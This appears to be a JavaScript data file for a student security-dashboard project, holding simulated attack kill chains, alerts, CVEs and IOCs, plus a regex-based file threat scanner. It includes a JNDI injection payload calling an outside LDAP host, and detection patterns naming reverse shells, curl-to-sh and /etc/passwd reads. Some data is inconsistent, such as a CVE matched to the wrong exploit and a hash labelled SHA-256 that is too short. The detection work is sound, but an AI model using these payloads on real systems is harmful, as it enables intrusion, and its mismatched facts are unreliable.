/* ============================================================
   data.js — Enterprise Threat Intelligence & Simulation Datasets
   CyberGuard AI · Infosys Internship Project
   ============================================================ */

/* ── Interactive Simulation Scenarios ─────────────────────── */
const ATTACK_SCENARIOS = [
  {
    id: 'ransomware',
    title: 'LockBit 3.0 Ransomware Staging',
    threatActor: 'LockBit Gang (FIN11)',
    severity: 'critical',
    targetAsset: 'Finance File Cluster (192.168.1.50)',
    cve: 'CVE-2024-3400 (CVSS 10.0)',
    description: 'Active adversary deploying LockBit 3.0 ransomware via compromised edge gateway, attempting shadow copy deletion and mass encryption.',
    killChain: [
      { step: 1, phase: 'Initial Access', technique: 'T1190 - Exploit Public-Facing App', detail: 'Exploited PAN-OS buffer overflow on perimeter gateway (103.21.244.9)', status: 'detected', time: '14:02:11' },
      { step: 2, phase: 'Execution', technique: 'T1059 - Command & Scripting Interpreter', detail: 'Spawned hidden PowerShell process with base64 encoded stager', status: 'detected', time: '14:02:45' },
      { step: 3, phase: 'Privilege Escalation', technique: 'T1068 - Exploitation for Priv Escalation', detail: 'Token impersonation against LSASS process memory to achieve SYSTEM rights', status: 'blocked', time: '14:03:12' },
      { step: 4, phase: 'Defense Evasion', technique: 'T1070 - Indicator Removal', detail: 'Attempted to clear Windows Security Event Log (vssadmin delete shadows)', status: 'blocked', time: '14:03:30' },
      { step: 5, phase: 'Impact', technique: 'T1486 - Data Encrypted for Impact', detail: 'Ransomware binary dropped: payload.exe (MD5: e4d909c290d0fb1ca068ffaddf22cbd0)', status: 'quarantined', time: '14:03:55' }
    ],
    aiConfidence: 98.4,
    aiModel: 'Isolation Forest + Random Forest Ensemble',
    xaiFeatures: [
      { feature: 'Command Line Entropy (Base64)', contribution: 38, impact: 'High Risk' },
      { feature: 'Process Lineage (powershell <- w3wp)', contribution: 27, impact: 'High Risk' },
      { feature: 'Volume Shadow Service Tampering', contribution: 21, impact: 'Critical' },
      { feature: 'Known LockBit Ransom Note String', contribution: 14, impact: 'Known Signature' }
    ],
    playbook: [
      { id: 'pb1', action: 'Isolate Host from VLAN', command: 'isolate-host --ip 192.168.1.50', status: 'ready' },
      { id: 'pb2', action: 'Block Ingress IP at Perimeter', command: 'firewall-block --ip 103.21.244.9', status: 'ready' },
      { id: 'pb3', action: 'Kill Malicious Process Tree', command: 'taskkill /PID 4820 /T /F', status: 'ready' },
      { id: 'pb4', action: 'Restore VSS Shadows from Backup', command: 'restore-vss --target 192.168.1.50', status: 'pending' }
    ]
  },
  {
    id: 'apt29',
    title: 'APT29 (Cozy Bear) Lateral Movement',
    threatActor: 'SVR Foreign Intelligence (APT29)',
    severity: 'critical',
    targetAsset: 'Primary Domain Controller (10.0.0.1)',
    cve: 'CVE-2024-21413 (CVSS 9.8)',
    description: 'Stealthy nation-state actor using Pass-the-Hash and Kerberos Golden Ticket forgery to establish persistence across domain controllers.',
    killChain: [
      { step: 1, phase: 'Reconnaissance', technique: 'T1595 - Active Scanning', detail: 'Internal subnet sweep probing ports 88 (Kerberos) & 389 (LDAP)', status: 'detected', time: '13:45:00' },
      { step: 2, phase: 'Credential Access', technique: 'T1110 - Brute Force / Spraying', detail: 'Low-and-slow password spraying against 350 enterprise domain accounts', status: 'detected', time: '13:50:22' },
      { step: 3, phase: 'Lateral Movement', technique: 'T1550 - Use Alternate Auth Material', detail: 'Pass-the-Hash executed from workstation WK-401 to DC-01 using NTLM hash', status: 'flagged', time: '13:54:10' },
      { step: 4, phase: 'Persistence', technique: 'T1098 - Account Manipulation', detail: 'Forged Kerberos TGT (Golden Ticket) with 10-year validity lifetime', status: 'blocked', time: '13:57:40' },
      { step: 5, phase: 'Exfiltration', technique: 'T1041 - Exfiltration Over C2', detail: 'Encrypted tunnel established to Russian VPS (185.56.80.14:443)', status: 'intercepted', time: '14:00:05' }
    ],
    aiConfidence: 96.8,
    aiModel: 'Graph Neural Network + Anomaly Detector',
    xaiFeatures: [
      { feature: 'Kerberos TGT Lifetime Anomaly (>10hr)', contribution: 42, impact: 'Critical' },
      { feature: 'Pass-the-Hash NTLM Signature Match', contribution: 29, impact: 'High Risk' },
      { feature: 'Impossible Travel / Geolocation Jump', contribution: 18, impact: 'High Risk' },
      { feature: 'LDAP Query Burst from Non-Admin Host', contribution: 11, impact: 'Medium' }
    ],
    playbook: [
      { id: 'pb1', action: 'Reset KRBTGT Password Twice (Kerberos Invalidation)', command: 'reset-krbtgt --domain corp.local --force', status: 'ready' },
      { id: 'pb2', action: 'Quarantine Workstation WK-401', command: 'edr-quarantine --host WK-401', status: 'ready' },
      { id: 'pb3', action: 'Revoke Compromised Domain Admin Tickets', command: 'klist purge --all', status: 'ready' },
      { id: 'pb4', action: 'Null-Route C2 IP 185.56.80.14', command: 'bgp-nullroute --ip 185.56.80.14/32', status: 'ready' }
    ]
  },
  {
    id: 'log4shell',
    title: 'Zero-Day JNDI Remote Code Execution',
    threatActor: 'Automated Botnet Swarm',
    severity: 'high',
    targetAsset: 'Public API Gateway (192.168.1.100)',
    cve: 'CVE-2024-27198 (CVSS 9.8)',
    description: 'Adversary injecting serialized JNDI lookup strings via HTTP User-Agent headers to trigger unauthenticated remote code execution.',
    killChain: [
      { step: 1, phase: 'Initial Access', technique: 'T1190 - Exploit Public-Facing App', detail: 'HTTP GET payload: ${jndi:ldap://194.26.135.11:1389/Exploit}', status: 'detected', time: '14:10:02' },
      { step: 2, phase: 'Execution', technique: 'T1059 - Command Execution', detail: 'Java runtime triggered outbound LDAP callback and deserialized payload', status: 'blocked', time: '14:10:04' },
      { step: 3, phase: 'Defense Evasion', technique: 'T1027 - Obfuscated Files', detail: 'Payload obfuscated using nested variable expansions: ${${lower:j}ndi}', status: 'flagged', time: '14:10:05' },
      { step: 4, phase: 'Command and Control', technique: 'T1071 - Application Layer Protocol', detail: 'Outbound TCP connection on port 1389 blocked at perimeter firewall', status: 'blocked', time: '14:10:06' }
    ],
    aiConfidence: 99.2,
    aiModel: 'Deep Learning String Analyzer + Suricata Signature',
    xaiFeatures: [
      { feature: 'JNDI / LDAP Injection Pattern Match', contribution: 51, impact: 'Critical' },
      { feature: 'Nested Expression Obfuscation', contribution: 26, impact: 'High Risk' },
      { feature: 'Threat Intelligence Malicious Scanner IP', contribution: 15, impact: 'Medium' },
      { feature: 'Outbound Port 1389 Anomaly', contribution: 8, impact: 'Medium' }
    ],
    playbook: [
      { id: 'pb1', action: 'Deploy WAF Virtual Patch (JNDI Filter)', command: 'waf-rule --add "jndi-block" --action drop', status: 'ready' },
      { id: 'pb2', action: 'Block Malicious Scanner Subnet', command: 'firewall-drop --cidr 194.26.135.0/24', status: 'ready' },
      { id: 'pb3', action: 'Restart Java Service with formatMsgNoLookups=true', command: 'systemctl restart api-gateway --with-env', status: 'ready' }
    ]
  }
];

/* ── Core Alert Feed Telemetry ────────────────────────────── */
const ALERTS = [
  { id: 1, time: '14:03:55', severity: 'critical', title: 'LockBit 3.0 Ransomware Staging', src: '103.21.244.9', dst: '192.168.1.50', tactic: 'TA0040', score: 98, protocol: 'HTTPS', country: 'CN' },
  { id: 2, time: '14:02:11', severity: 'critical', title: 'PAN-OS Gateway Zero-Day Exploit (CVE-2024-3400)', src: '45.142.212.33', dst: '10.0.0.254', tactic: 'TA0001', score: 96, protocol: 'HTTPS', country: 'RU' },
  { id: 3, time: '13:54:10', severity: 'high', title: 'Pass-the-Hash Lateral Movement to Domain Controller', src: '192.168.2.30', dst: '10.0.0.1', tactic: 'TA0008', score: 91, protocol: 'SMB', country: 'INT' },
  { id: 4, time: '13:48:22', severity: 'high', title: 'Anomalous Data Volume Over DNS Tunnel (47 GB)', src: '192.168.1.80', dst: '8.8.8.8', tactic: 'TA0010', score: 87, protocol: 'DNS', country: 'US' },
  { id: 5, time: '13:40:05', severity: 'medium', title: 'High-Velocity SYN Port Sweep (Ports 1-1024)', src: '77.37.191.0', dst: '10.0.0.1', tactic: 'TA0043', score: 74, protocol: 'TCP', country: 'DE' },
  { id: 6, time: '13:35:18', severity: 'medium', title: 'Off-Hours Kerberos Ticket Granting Service Request', src: '192.168.1.60', dst: '10.0.0.1', tactic: 'TA0006', score: 68, protocol: 'Kerberos', country: 'INT' },
  { id: 7, time: '13:22:45', severity: 'low', title: 'TLS Certificate Hostname Mismatch (MitM Flag)', src: '10.0.1.15', dst: '185.199.108.1', tactic: 'TA0005', score: 44, protocol: 'TLS', country: 'FR' },
  { id: 8, time: '13:10:02', severity: 'low', title: 'Multiple Failed SSH Authentication Retries (Service Account)', src: '10.0.0.45', dst: '10.0.0.5', tactic: 'TA0001', score: 38, protocol: 'SSH', country: 'INT' }
];

/* ── Sparklines & Metrics ─────────────────────────────────── */
const SPARKS = {
  critical: [3, 5, 2, 6, 4, 8, 5, 12],
  threats: [110, 135, 125, 150, 142, 168, 150, 187],
  incidents: [6, 4, 7, 5, 6, 8, 6, 9],
  blocked: [85, 88, 86, 90, 89, 92, 91, 94]
};

/* ── Hourly Event Distribution (24 Hours) ─────────────────── */
const HOURLY = {
  labels: ['00:00', '02:00', '04:00', '06:00', '08:00', '10:00', '12:00', '14:00', '16:00', '18:00', '20:00', '22:00'],
  critical: [2, 1, 1, 2, 5, 14, 22, 35, 28, 32, 26, 18],
  high: [4, 3, 4, 5, 12, 28, 36, 52, 44, 48, 42, 34],
  medium: [10, 8, 7, 10, 24, 55, 68, 90, 78, 88, 80, 62]
};

/* ── Attack Vector Breakdown ──────────────────────────────── */
const ATTACK_TYPES = {
  labels: ['Ransomware Staging', 'Exploit Public App', 'Credential Theft', 'Lateral Movement', 'Data Exfiltration', 'C2 Communication', 'DDoS / Syn Flood', 'Zero-Day Probing'],
  data: [26, 21, 18, 14, 11, 10, 8, 6],
  colors: ['#ef4444', '#f97316', '#eab308', '#a855f7', '#ec4899', '#3b82f6', '#06b6d4', '#64748b']
};

/* ── Weekly Trend ─────────────────────────────────────────── */
const WEEKLY = {
  labels: ['Mon', 'Tue', 'Wed', 'Thu', 'Fri', 'Sat', 'Sun'],
  detected: [245, 312, 289, 367, 421, 195, 228],
  blocked: [220, 295, 271, 348, 398, 183, 210],
  resolved: [198, 278, 255, 325, 370, 170, 195]
};

/* ── MITRE ATT&CK Framework Tactics ───────────────────────── */
const MITRE = [
  { id: 'TA0043', name: 'Reconnaissance', count: 8, techniques: ['T1595 - Active Scanning', 'T1592 - Gather Victim Host Info', 'T1589 - Gather Identity Info'] },
  { id: 'TA0042', name: 'Resource Dev', count: 5, techniques: ['T1583 - Acquire Infrastructure', 'T1584 - Compromise Infrastructure'] },
  { id: 'TA0001', name: 'Initial Access', count: 19, techniques: ['T1190 - Exploit Public-Facing App', 'T1566 - Phishing', 'T1133 - External Remote Services'] },
  { id: 'TA0002', name: 'Execution', count: 14, techniques: ['T1059 - Command and Scripting Interpreter', 'T1203 - Exploitation for Client Execution'] },
  { id: 'TA0003', name: 'Persistence', count: 11, techniques: ['T1098 - Account Manipulation', 'T1136 - Create Account', 'T1543 - Create System Process'] },
  { id: 'TA0004', name: 'Privilege Escalation', count: 9, techniques: ['T1548 - Abuse Elevation Control', 'T1068 - Exploitation for Privilege Escalation'] },
  { id: 'TA0005', name: 'Defense Evasion', count: 22, techniques: ['T1070 - Indicator Removal', 'T1027 - Obfuscated Files', 'T1562 - Impair Defenses'] },
  { id: 'TA0006', name: 'Credential Access', count: 17, techniques: ['T1110 - Brute Force', 'T1555 - Credentials from Password Stores', 'T1003 - OS Credential Dumping'] },
  { id: 'TA0007', name: 'Discovery', count: 13, techniques: ['T1046 - Network Service Scanning', 'T1082 - System Information Discovery'] },
  { id: 'TA0008', name: 'Lateral Movement', count: 10, techniques: ['T1021 - Remote Services', 'T1550 - Use Alternate Authentication Material'] },
  { id: 'TA0009', name: 'Collection', count: 16, techniques: ['T1119 - Automated Collection', 'T1056 - Input Capture'] },
  { id: 'TA0011', name: 'Command & Control', count: 21, techniques: ['T1071 - Application Layer Protocol', 'T1095 - Non-Application Layer Protocol'] },
  { id: 'TA0010', name: 'Exfiltration', count: 12, techniques: ['T1041 - Exfiltration Over C2 Channel', 'T1048 - Exfiltration Over Alternative Protocol'] },
  { id: 'TA0040', name: 'Impact', count: 7, techniques: ['T1486 - Data Encrypted for Impact', 'T1489 - Service Stop', 'T1490 - Inhibit System Recovery'] }
];

/* ── CVE Vulnerability Intelligence Feed ──────────────────── */
const CVES = [
  { id: 'CVE-2024-3400', name: 'Palo Alto PAN-OS OS Command Injection', cvss: 10.0, severity: 'critical', affected: 'PAN-OS 10.2, 11.0, 11.1', status: 'Patched', exploited: true },
  { id: 'CVE-2024-21413', name: 'Microsoft Outlook Remote Code Execution (MonikerLink)', cvss: 9.8, severity: 'critical', affected: 'Microsoft 365, Office 2016-2024', status: 'Active', exploited: true },
  { id: 'CVE-2024-27198', name: 'JetBrains TeamCity Authentication Bypass', cvss: 9.8, severity: 'critical', affected: 'TeamCity < 2023.11.4', status: 'Active', exploited: true },
  { id: 'CVE-2024-1709', name: 'ConnectWise ScreenConnect Auth Bypass', cvss: 10.0, severity: 'critical', affected: 'ScreenConnect < 23.9.8', status: 'Patched', exploited: true },
  { id: 'CVE-2024-23897', name: 'Jenkins CLI Arbitrary File Read Vulnerability', cvss: 9.8, severity: 'critical', affected: 'Jenkins Core < 2.442', status: 'Active', exploited: false },
  { id: 'CVE-2024-21888', name: 'Ivanti Connect Secure Privilege Escalation RCE', cvss: 8.8, severity: 'high', affected: 'Connect Secure < 22.7.4', status: 'Patched', exploited: true },
  { id: 'CVE-2024-20353', name: 'Cisco ASA and FTD Web Services Denial of Service', cvss: 8.6, severity: 'high', affected: 'ASA Software < 9.18.4', status: 'Active', exploited: false },
  { id: 'CVE-2024-29824', name: 'Ivanti Endpoint Manager SQL Injection (Core Server)', cvss: 9.6, severity: 'critical', affected: 'EPM 2022 SU5 and earlier', status: 'Active', exploited: true }
];

/* ── Global Geolocation Threat Hotspots ────────────────────── */
const GEO = [
  { country: 'China', x: 76, y: 38, count: 342, color: '#ef4444' },
  { country: 'Russia', x: 62, y: 28, count: 218, color: '#f97316' },
  { country: 'United States', x: 20, y: 38, count: 187, color: '#eab308' },
  { country: 'Ukraine', x: 57, y: 33, count: 124, color: '#ef4444' },
  { country: 'Brazil', x: 30, y: 62, count: 98, color: '#f97316' },
  { country: 'India', x: 70, y: 46, count: 76, color: '#eab308' },
  { country: 'Germany', x: 52, y: 32, count: 65, color: '#3b82f6' },
  { country: 'North Korea', x: 80, y: 36, count: 54, color: '#a855f7' }
];

/* ── Asset Criticality & Risk Distribution ────────────────── */
const ASSETS = [
  { name: '🖥️ Production Web Cluster', score: 88, change: '+12', cls: 'sf-red' },
  { name: '🗄️ Customer Financial Database', score: 76, change: '+8', cls: 'sf-org' },
  { name: '📧 Corporate Email Exchange', score: 71, change: '+5', cls: 'sf-org' },
  { name: '🔑 Active Directory Domain Controller', score: 65, change: '-3', cls: 'sf-yel' },
  { name: '🛡️ Perimeter Firewall Gateways', score: 48, change: '-8', cls: 'sf-yel' },
  { name: '💻 Developer Endpoints (VLAN 40)', score: 42, change: '+2', cls: 'sf-grn' },
  { name: '☁️ AWS Production S3 Buckets', score: 38, change: '-5', cls: 'sf-grn' }
];

/* ── Actionable SOC Recommendations ───────────────────────── */
const RECS = [
  { id: 1, priority: 'CRITICAL', title: 'Emergency Containment: Patch CVE-2024-3400', desc: 'PAN-OS command injection is actively exploited. Deploy hotfix 11.1.2-h3 across border firewalls to sever active reverse shells.', tags: ['CVE-2024-3400', 'Initial Access', 'Firewall'], effort: 'Low (15 min)', impact: 'Critical Prevention' },
  { id: 2, priority: 'CRITICAL', title: 'Blackhole Malicious Ingress CIDR 103.21.244.0/24', desc: 'Over 450 automated SQL injection & directory traversal payloads originated from this prefix in the last 2 hours.', tags: ['SQL Injection', 'TA0009', 'Perimeter'], effort: 'Low (5 min)', impact: 'High Shielding' },
  { id: 3, priority: 'HIGH', title: 'Invalidate Compromised Kerberos TGT Tickets', desc: 'Pass-the-Hash activity detected against Primary Domain Controller. Trigger dual KRBTGT password reset to neutralize Golden Tickets.', tags: ['Pass-the-Hash', 'Kerberos', 'Active Directory'], effort: 'Medium (30 min)', impact: 'Domain Recovery' },
  { id: 4, priority: 'HIGH', title: 'Quarantine Workstation WK-401 & Capture Memory Image', desc: 'Endpoint exhibiting beaconing activity to known Russian bulletproof hosting provider (185.56.80.14). Isolate via EDR agent.', tags: ['Beaconing', 'TA0011', 'EDR Response'], effort: 'Low (10 min)', impact: 'Stop Lateral Spread' },
  { id: 5, priority: 'MEDIUM', title: 'Enforce DNS Response Policy Zones (RPZ) Filter', desc: 'Unusual volumetric DNS query patterns suggest DNS-based data tunneling. Route DNS queries through filtered resolver.', tags: ['DNS Exfiltration', 'TA0010', 'Data Protection'], effort: 'Medium (45 min)', impact: 'Data Leak Defense' }
];

/* ── Threat Intelligence Feeds ────────────────────────────── */
const TI_FEEDS = [
  { name: 'AlienVault OTX (Open Threat Exchange)', status: 'active', iocs: 12482, updated: '2 min ago', health: 98 },
  { name: 'VirusTotal Intelligence API', status: 'active', iocs: 8934, updated: '5 min ago', health: 100 },
  { name: 'Shodan Realtime Port Monitor', status: 'active', iocs: 5621, updated: '8 min ago', health: 95 },
  { name: 'MISP Threat Sharing Community', status: 'active', iocs: 9178, updated: '12 min ago', health: 97 },
  { name: 'ThreatFox Malware IOC Database', status: 'active', iocs: 3245, updated: '15 min ago', health: 100 },
  { name: 'Emerging Threats Rule Feed', status: 'warning', iocs: 7832, updated: '43 min ago', health: 72 }
];

/* ── Verified Indicators of Compromise (IOCs) ─────────────── */
const IOCS = [
  { type: 'IP Address', value: '103.21.244.9', confidence: 98, threat: 'APT29 (Cozy Bear)', tags: ['scanner', 'bruteforce', 'exploit'], first: '2024-01-15' },
  { type: 'IP Address', value: '185.56.80.14', confidence: 95, threat: 'LockBit 3.0 C2', tags: ['ransomware', 'c2-beacon', 'encrypted'], first: '2024-02-20' },
  { type: 'SHA-256 Hash', value: 'e4d909c290d0fb1ca068ffaddf22cbd0a3f5b8c1', confidence: 94, threat: 'Emotet Stager', tags: ['malware', 'dropper', 'stealth'], first: '2024-03-01' },
  { type: 'Domain', value: 'update-sys32-auth[.]com', confidence: 91, threat: 'Cobalt Strike TeamServer', tags: ['c2', 'dns-tunnel', 'phishing'], first: '2024-03-08' },
  { type: 'URL Endpoint', value: 'hxxp://cdn-js[.]ru/payload.bin', confidence: 88, threat: 'Qakbot Loader', tags: ['dropper', 'phishing', 'rce'], first: '2024-03-12' },
  { type: 'IP Address', value: '45.142.212.33', confidence: 85, threat: 'Sandworm Team', tags: ['apt', 'lateral-movement', 'ssh-spray'], first: '2024-03-15' }
];

/* ── Baseline Security Posture Dimensions ─────────────────── */
const POSTURE = {
  overall: 74,
  labels: ['Threat Detection', 'Incident Response', 'Vulnerability Mgmt', 'Identity & Access', 'Network Security', 'Data Protection'],
  scores: [82, 70, 68, 72, 94, 91]
};

/* ── Network Gateway Telemetry (Hourly) ───────────────────── */
const NET_FLOW = {
  labels: ['06:00', '08:00', '10:00', '12:00', '14:00', '16:00', '18:00', '20:00'],
  inbound: [120, 480, 890, 1050, 980, 1200, 1450, 1890],
  outbound: [80, 320, 650, 820, 760, 950, 1120, 1480],
  blocked: [15, 65, 120, 180, 155, 210, 290, 380]
};

/* ── Anomaly Events Log ───────────────────────────────────── */
const ANOMALIES = [
  { time: '14:03', type: 'crit', title: 'LockBit C2 Staging Beacon Intercepted', desc: 'Outbound TLS traffic on port 443 with anomalous packet intervals matching LockBit 3.0 Jitter Profile.' },
  { time: '13:54', type: 'crit', title: 'Kerberos Admin Privilege Escalation Anomaly', desc: 'svc_sqldb account unexpectedly issued Ticket Granting Service with Domain Admin privileges.' },
  { time: '13:48', type: 'warn', title: 'Abnormal DNS Query Length & Frequency (+3.8σ)', desc: 'Host 192.168.1.80 issued 24,000 subdomains to external resolver within 6 minutes (DNS tunneling).' },
  { time: '13:35', type: 'warn', title: 'Off-Hours Authentication Spike', desc: '312 failed login attempts detected against active Active Directory accounts between 02:00-03:00.' },
  { time: '13:10', type: 'info', title: 'TOR Exit Node Connection Attempt', desc: 'Inbound session flagged from known TOR exit node 198.96.155.3 to external VPN portal.' }
];

/* ══════════════════════════════════════════════════════════════
   ADVANCED FILE RISK ANALYZER ENGINE
   ══════════════════════════════════════════════════════════════ */
const THREAT_PATTERNS = [
  { name: 'SQL Injection (SQLi)', re: /(\bUNION\b|\bSELECT\b.{0,25}\bFROM\b|\bDROP\b\s+\bTABLE\b|\b1=1\b|'--|;\s*DROP|\bEXEC\b\s*\(|INFORMATION_SCHEMA)/i, sev: 'critical', score: 25, mitre: 'T1190', desc: 'Injected SQL control statements attempting database compromise or credential dump' },
  { name: 'Cross-Site Scripting (XSS)', re: /(<script[\s>]|javascript\s*:|on(?:error|load|click)\s*=\s*["\']|document\.cookie|alert\s*\(|window\.location)/i, sev: 'critical', score: 22, mitre: 'T1189', desc: 'Script payload injected to hijack browser sessions or execute unauthorized browser actions' },
  { name: 'Remote OS Command Injection', re: /(\|\s*(?:bash|sh|cmd|powershell)|;\s*rm\s+-|;\s*cat\s+\/etc|`[^`]{1,80}`|\$\([^)]{1,80}\)|&&\s*curl|&&\s*wget)/i, sev: 'critical', score: 25, mitre: 'T1059', desc: 'Arbitrary shell command execution chaining via unvalidated input parameters' },
  { name: 'Hardcoded Secret / Private Key', re: /(password\s*[:=]\s*["\']?[^\s"\'}]+|api[_-]?key\s*[:=]\s*["\']?[A-Za-z0-9_-]{16,}|secret[_-]?key|-----BEGIN\s+(?:RSA\s+)?PRIVATE\s+KEY)/i, sev: 'critical', score: 28, mitre: 'T1552', desc: 'Plaintext cryptographic keys, API access tokens, or database passwords exposed in file' },
  { name: 'Directory Traversal / LFI', re: /(\.\.\/){2,}|(\.\.\\){2,}|%2e%2e%2f|%252e%252e|\/etc\/(?:passwd|shadow|hosts)/i, sev: 'high', score: 18, mitre: 'T1006', desc: 'Path traversal evasion attempting unauthorized reading of sensitive server configuration files' },
  { name: 'Brute Force Authentication Burst', re: /(failed\s+(?:login|password|auth)|invalid\s+(?:password|credentials|user)|authentication\s+failed|HTTP\/1\.[01]"\s+401\s+\d+)/i, sev: 'high', score: 15, mitre: 'T1110', desc: 'Repeated unsuccessful login attempts characteristic of automated credential stuffing' },
  { name: 'Ransomware / Malware Signature', re: /(lockbit|wannacry|revil|darkside|blackcat|mimikatz|meterpreter|beacon\.exe|vssadmin\s+delete|shadowcopy)/i, sev: 'critical', score: 26, mitre: 'T1486', desc: 'Signatures matching known ransomware strains or memory dumping post-exploitation tools' },
  { name: 'Command & Control (C2) Beaconing', re: /(\b(?:beacon|c2|agent)\s*[:=]|reverse_shell|nc\s+-e\s+\/bin\/|curl\s+-[sS]*\s+http.*\|\s*sh)/i, sev: 'critical', score: 22, mitre: 'T1071', desc: 'Reverse shell invocation or polling traffic to command and control infrastructure' },
  { name: 'Base64 Obfuscated Payload', re: /(?:[A-Za-z0-9+/]{44,}={0,2})/, sev: 'medium', score: 10, mitre: 'T1027', desc: 'High-entropy base64 encoded string often used to bypass basic IDS/WAF string filters' },
  { name: 'Malicious Tool User-Agent', re: /(sqlmap|nikto|nessus|nmap|masscan|zgrab|gobuster|dirbuster|metasploit)/i, sev: 'high', score: 14, mitre: 'T1595', desc: 'Header fingerprint matching automated penetration testing or vulnerability exploitation tools' },
  { name: 'JNDI / Log4Shell Ingress Probe', re: /\$\{jndi:(?:ldap|rmi|dns|nis|iiop):\/\//i, sev: 'critical', score: 28, mitre: 'T1190', desc: 'Log4j / JNDI injection string attempting remote classloading execution (CVE-2021-44228)' }
];

const IP_RE = /\b((?:25[0-5]|2[0-4]\d|[01]?\d\d?)\.){3}(?:25[0-5]|2[0-4]\d|[01]?\d\d?)\b/g;
const PRIVATE_IP = /^(10\.|172\.(1[6-9]|2\d|3[01])\.|192\.168\.|127\.0\.0\.1)/;

function analyzeFileContent(content, fileName) {
  const ext = fileName.split('.').pop().toLowerCase();
  const lines = content.split('\n');
  const findings = {};
  const ips = new Set();
  const highlightedLines = [];

  let accumulatedScore = 0;

  lines.forEach((line, idx) => {
    const trimmed = line.trim();
    if (!trimmed) return;

    // IP Extraction
    const matches = line.match(IP_RE) || [];
    matches.forEach(ip => ips.add(ip));

    let matchedRule = null;

    THREAT_PATTERNS.forEach(p => {
      if (p.re.test(line)) {
        if (!findings[p.name]) {
          findings[p.name] = { ...p, count: 0, examples: [], re: undefined };
        }
        findings[p.name].count++;
        accumulatedScore += p.score / Math.max(1, findings[p.name].count * 0.4);
        if (findings[p.name].examples.length < 3) {
          findings[p.name].examples.push({ lineNum: idx + 1, text: trimmed.substring(0, 140) });
        }
        if (!matchedRule) matchedRule = p;
      }
    });

    if (matchedRule || highlightedLines.length < 50) {
      highlightedLines.push({
        num: idx + 1,
        text: trimmed.substring(0, 160),
        threat: matchedRule ? matchedRule.name : null,
        sev: matchedRule ? matchedRule.sev : null
      });
    }
  });

  const findingsList = Object.values(findings).sort((a, b) => {
    const order = { critical: 4, high: 3, medium: 2, low: 1 };
    return (order[b.sev] - order[a.sev]) || (b.count - a.count);
  });

  const counts = { critical: 0, high: 0, medium: 0, low: 0 };
  findingsList.forEach(f => {
    if (f.sev === 'critical') counts.critical += f.count;
    else if (f.sev === 'high') counts.high += f.count;
    else if (f.sev === 'medium') counts.medium += f.count;
    else counts.low += f.count;
  });

  const finalScore = Math.min(100, Math.round(accumulatedScore));
  const riskLevel = finalScore >= 80 ? 'CRITICAL' : finalScore >= 60 ? 'HIGH' : finalScore >= 35 ? 'MEDIUM' : finalScore >= 10 ? 'LOW' : 'CLEAN';
  const riskColor = finalScore >= 80 ? '#ef4444' : finalScore >= 60 ? '#f97316' : finalScore >= 35 ? '#eab308' : '#22c55e';

  const externalIPs = [...ips].filter(ip => !PRIVATE_IP.test(ip)).slice(0, 16);
  const internalIPs = [...ips].filter(ip => PRIVATE_IP.test(ip)).slice(0, 16);

  // Remediation Action Plan
  const actionPlan = [];
  if (findings['SQL Injection (SQLi)']) {
    actionPlan.push({ priority: 'CRITICAL', task: 'Implement Parameterized Prepared Statements and enable Web Application Firewall (WAF) SQLi rules.' });
  }
  if (findings['Hardcoded Secret / Private Key']) {
    actionPlan.push({ priority: 'CRITICAL', task: 'Immediately revoke and rotate all exposed API credentials and private cryptographic keys.' });
  }
  if (findings['Ransomware / Malware Signature'] || findings['Command & Control (C2) Beaconing']) {
    actionPlan.push({ priority: 'CRITICAL', task: 'Quarantine infected host immediately from enterprise network to prevent lateral expansion.' });
  }
  if (findings['Brute Force Authentication Burst']) {
    actionPlan.push({ priority: 'HIGH', task: 'Enforce rate-limiting and require Multi-Factor Authentication (MFA) on external auth portals.' });
  }
  if (findings['Directory Traversal / LFI']) {
    actionPlan.push({ priority: 'HIGH', task: 'Sanitize file path parameters and enforce chroot jail restrictions on web service user.' });
  }
  if (actionPlan.length === 0) {
    actionPlan.push({ priority: 'INFO', task: 'File shows no acute exploit triggers. Continue periodic SIEM baseline monitoring.' });
  }

  return {
    score: finalScore,
    riskLevel,
    riskColor,
    findings: findingsList,
    signatures: findingsList,
    counts,
    externalIPs,
    internalIPs,
    highlightedLines: highlightedLines.slice(0, 80),
    fileInfo: {
      name: fileName,
      ext: ext.toUpperCase(),
      lines: lines.length,
      bytes: content.length,
      threatCount: Object.values(findings).reduce((s, f) => s + f.count, 0)
    },
    actionPlan,
    scannedAt: new Date().toLocaleTimeString()
  };
}

/* ── Utility Helpers ──────────────────────────────────────── */
function iocColor(conf) {
  if (conf >= 90) return '#ef4444';
  if (conf >= 75) return '#f97316';
  if (conf >= 60) return '#eab308';
  return '#3b82f6';
}

function scoreColor(score) {
  if (score >= 70) return '#22c55e';
  if (score >= 50) return '#eab308';
  return '#ef4444';
}

function fileIcon(ext) {
  const map = { log: '📄', csv: '📊', json: '📋', txt: '📝', xml: '📑', pcap: '🌐' };
  return map[ext.toLowerCase()] || '📁';
}
